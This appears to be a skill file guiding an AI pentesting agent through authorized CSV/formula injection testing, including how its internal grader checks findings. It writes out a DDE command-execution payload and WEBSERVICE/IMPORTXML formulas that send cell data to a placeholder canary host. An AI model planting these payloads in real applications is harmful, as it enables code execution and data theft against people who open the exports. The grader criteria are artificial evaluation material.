---
name: csv-injection
description: "Invoke this skill when the task is authorized offensive testing for CSV/formula injection: getting a planted formula to land unescaped in a spreadsheet export, the exact trigger-character and DDE payload shapes the impact oracle recognizes, and why a quoted field still counts but an apostrophe-defused one doesn't."
---

# CSV / formula injection: plant a formula, prove it survives into the actual export

A field that accepts `=1+1` with no error is a lead; **that same answer actually being a spreadsheet export (by its content type or download filename), with the formula still unescaped at the start of a field**, is the finding. The impact oracle (`agent/impact_csv_write.go`, `judgeCSVInjection`/`looksLikeSpreadsheetExport`/`formulaLandsUnescaped`) checks both halves together: the cited answer has to actually be something a spreadsheet program opens (`Content-Type` containing `csv`/`ms-excel`/`spreadsheetml`/`opendocument.spreadsheet`/`tab-separated`, or a `Content-Disposition` filename ending `.csv`/`.xls`/`.xlsx`/`.ods`/`.tsv`), and the payload has to still be sitting unescaped at the start of a field in that export's body. A CSV double-quote immediately before the payload doesn't defeat it (Excel still executes a quoted field's leading character), but a leading apostrophe does — spreadsheet programs treat that as "force this to be text," which is a real, working defense, and the oracle correctly refuses the claim when it's present.

## Step 1: find a value that ends up in an exported spreadsheet

Any user-supplied field that a "download as CSV/Excel" feature later includes: a display name, an address, a comment, an order note, a custom field in a CRM-style app. The export doesn't have to be immediate — plant the value first, then trigger whatever admin/reporting feature generates the export later.

## Step 2: pick a payload shape the target spreadsheet program actually executes

A trigger character (`=`, `+`, `@`, or `-`) followed by:
- **A function call**: `=1+1`, `=cmd|' /c calc'!A1` (the classic Excel DDE payload — note the trigger is followed by a short command-ish token, *then* the pipe, not the pipe immediately after the trigger), `=HYPERLINK("http://<canary>/",  "click")` (phishing/tracking via a clickable cell).
- **A data-exfiltration function**: `=WEBSERVICE("http://<canary>/?d="&A1)`, `=IMPORTXML("http://<canary>/?d="&A1, "//a")`, `=IMPORTDATA(...)`, `=IMPORTRANGE(...)` — these can read other cells in the sheet (potentially another user's exported row, if the export batches multiple records) and send them to a URL you control, turning a formula-injection finding into real data exfiltration once someone opens the file.
- Use `dnslog` (or an HTTP-capable canary you control) as the exfiltration endpoint for any `IMPORT*`/`WEBSERVICE` payload, never a public OAST service, matching this session's standing OOB policy.

## Step 3: confirm it survived into the actual export, not just the stored value

Trigger the export feature and fetch its answer — check `Content-Type`/`Content-Disposition` to confirm it's genuinely a spreadsheet download, then inspect the raw body for your payload's exact field: it has to start with the trigger character, optionally preceded by a double-quote (still exploitable), but *not* preceded by an apostrophe or otherwise re-escaped (that's a real defense — if you see one, the application already defuses this and there's nothing to report for that field).

## Boundaries

- Use only `dnslog` or infrastructure you control for any exfiltration-shaped payload (`WEBSERVICE`/`IMPORTXML`/etc.) — never point one at a third party.
- The actual impact (code execution via DDE, data exfiltration via `IMPORTXML`) only materializes if a human opens the file in a vulnerable configuration (DDE prompts are disabled by default in current Excel) — state this honestly in the report rather than overclaiming automatic code execution.

## Reporting bar

Cite the export answer: its `Content-Type`/`Content-Disposition` showing it's a real spreadsheet download, and the body showing your trigger-character payload sitting unescaped (or merely quoted) at the start of a field. `judgeCSVInjection` doesn't credit a payload accepted into storage but never actually exported, and treats a leading apostrophe in the export as a genuine, working defense — don't cite a field the application has already defused.

## References

- PortSwigger Web Security Academy and OWASP, CSV Injection: the trigger-character/DDE-payload taxonomy and the `IMPORTXML`/`WEBSERVICE` exfiltration-function catalog Step 2 follows.
